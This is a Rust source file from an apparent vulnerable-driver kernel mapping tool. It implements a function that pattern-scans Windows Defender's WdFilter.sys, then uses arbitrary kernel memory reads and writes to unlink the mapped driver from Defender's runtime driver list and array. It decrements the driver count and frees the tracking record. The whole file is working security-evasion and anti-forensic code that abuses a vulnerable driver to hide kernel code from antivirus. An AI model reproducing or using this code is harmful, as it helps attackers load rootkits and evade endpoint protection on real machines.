use std::mem::offset_of;
use std::path::Path;
use peload_rs::backend::LoaderBackend;
use winkernl_rs::sys::{LIST_ENTRY, UNICODE_STRING};
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::mapper::cache::PatternSearch;
use crate::mapper::err::MapErr;
use crate::mapper::module::get_module_from_modules;
use crate::mapper::VulnDriverMap;

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn clear_wdfilter_driver(&mut self) -> Result<(), MapErr<T::E>> {
        #[cfg(feature = "logs")]
        log::info!("Clearing WdFilter driver...");
        let wdfilter = get_module_from_modules("WdFilter.sys", &self.loaded).map_err(MapErr::ModuleNotFound)?;
        let pattern = PatternSearch {
            pattern: vec![Some(0x48), Some(0x8B), Some(0x0D), None, None, None, None, Some(0xFF), Some(0x05)],
            offset: 0,
        };
        let windows_dir = std::env::var("WINDIR").unwrap_or_else(|_| r"C:\Windows".to_string());
        let path = wdfilter.fullpath.replace(r"\SystemRoot", &windows_dir);
        let runt_driver_lists_addr = self.search_pattern(&[pattern], "WdFilter.sys", &path, "PAGE")?.ok_or(MapErr::RuntimeDriversListNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver lists pattern found at address {:#x}", runt_driver_lists_addr);
        let pattern = PatternSearch {
            pattern: vec![Some(0xff), Some(0x05), None, None, None, None, Some(0x48), Some(0x39), Some(0x11)],
            offset: 0
        };
        let runt_drivers_count_addr = self.search_pattern(&[pattern], "WdFilter.sys", &path, "PAGE")?.ok_or(MapErr::RuntimeDriversCountNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver count pattern found at address {:#x}",runt_drivers_count_addr);
        let pattern = [
            PatternSearch {
                pattern: vec![Some(0x89), None, None, Some(0xE8), None, None, None, None, None, None, None, None, None, None, None, Some(0xE9)],
                offset: 3,
            },
            PatternSearch {
                pattern: vec![Some(0x89), None, Some(0x08), None, None, None, Some(0xE8), None, None, None, None, None, None, None, None, None, None, None, Some(0xE9)],
                offset: 6,
            }
        ];
        let free_driver_info_ex_addr = self.search_pattern(&pattern, "WdFilter.sys", &path, "PAGE")?.ok_or(MapErr::FreeDriversInfoExNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("FreeDriverInfoEx pattern found at address {:#x}", free_driver_info_ex_addr);
        let runt_driver_list = self.read_and_resolve_rel_addr(VirtAddr::new(runt_driver_lists_addr), 64, Some(4))?.ok_or(MapErr::ResolveRuntimeDriversList)?;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver list address = {:#x}", runt_driver_list);
        let runt_driver_list_head = runt_driver_list - 8;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver list head address = {:#x}", runt_driver_list_head);
        let runt_driver_count = self.read_and_resolve_rel_addr(VirtAddr::new(runt_drivers_count_addr), 64, Some(4))?.ok_or(MapErr::ResolveRuntimeDriversListCount)?;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver count address = {:#x}", runt_driver_count);
        let runt_driver_array = runt_driver_count + 8;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver array ptr address = {:#x}", runt_driver_array);
        let runt_driver_array = self.read_memory_t::<u64>(runt_driver_array)?;
        #[cfg(feature = "logs")]
        log::debug!("Runtime driver array address = {:#x}", runt_driver_array);
        let free_drv_info_ex = self.read_and_resolve_rel_addr(VirtAddr::new(free_driver_info_ex_addr), 64, Some(4))?.ok_or(MapErr::ResolveFreeDriverInfoEx)?;
        #[cfg(feature = "logs")]
        log::debug!("FreeDriverInfoEx address = {:#x}", free_drv_info_ex);
        let mut entry = self.read_memory_t::<u64>(runt_driver_list_head)?;
        while entry != runt_driver_list_head {
            if let Ok(unicode) = self.read_memory_t::<UNICODE_STRING>(entry + 0x10) {
                let mut buffer = vec![0u8; unicode.Length as usize];
                self.vuln_read_memory(VirtAddr::new(unicode.Buffer as u64), &mut buffer)?;
                let utf16: Vec<u16> = buffer.chunks_exact(2).map(|chunk| u16::from_le_bytes([chunk[0], chunk[1]])).collect();
                let un_name = String::from_utf16_lossy(&utf16);
                let file_name = Path::new(&self.driver_path).file_name().unwrap().to_string_lossy().to_string();
                if un_name.contains(&file_name) {
                    let mut removed = false;
                    let same_idx_list = entry - 0x10;
                    #[cfg(feature = "logs")]
                    log::debug!("idxls = {:#x}", same_idx_list);
                    for i in 0..256 {
                        let addr = runt_driver_array + (i * 8);
                        let drv = self.read_memory_t::<u64>(addr)?;
                        if drv == same_idx_list {
                            let emptyval = runt_driver_count + 1;
                            self.write_memory_t(addr, emptyval)?;
                            removed = true;
                        }
                    }
                    if !removed {
                        return Err(MapErr::RemoveRuntDrvList)
                    }

                    let list = self.read_memory_t::<LIST_ENTRY>(entry)?;
                    self.write_memory_t(list.Flink as u64 + offset_of!(LIST_ENTRY, Blink) as u64, list.Blink)?;
                    self.write_memory_t(list.Blink as u64 + offset_of!(LIST_ENTRY, Flink) as u64, list.Flink)?;

                    let mut current = self.read_memory_t::<u32>(runt_driver_count)?;
                    current -= 1;
                    self.write_memory_t(runt_driver_count, current)?;

                    let driver_info = entry - 0x20;
                    #[cfg(feature = "logs")]
                    log::debug!("Driver info address = {:#x}", driver_info);
                    let magic = self.read_memory_t::<u16>(driver_info)?;
                    if magic != 0xDA18 {
                        #[cfg(feature = "logs")]
                        log::error!("Invalid magic value (={:#x})", magic);
                        return Err(MapErr::InvalidMagicDriverData)
                    }
                    self.call_function(VirtAddr::new(free_drv_info_ex), driver_info, 0, 0, 0)?;
                }
            }
            entry = self.read_memory_t(entry + offset_of!(LIST_ENTRY, Flink) as u64)?;
        }
        #[cfg(feature = "logs")]
        log::info!("WdFilter cleanup completed successfully.");
        Ok(())
    }
}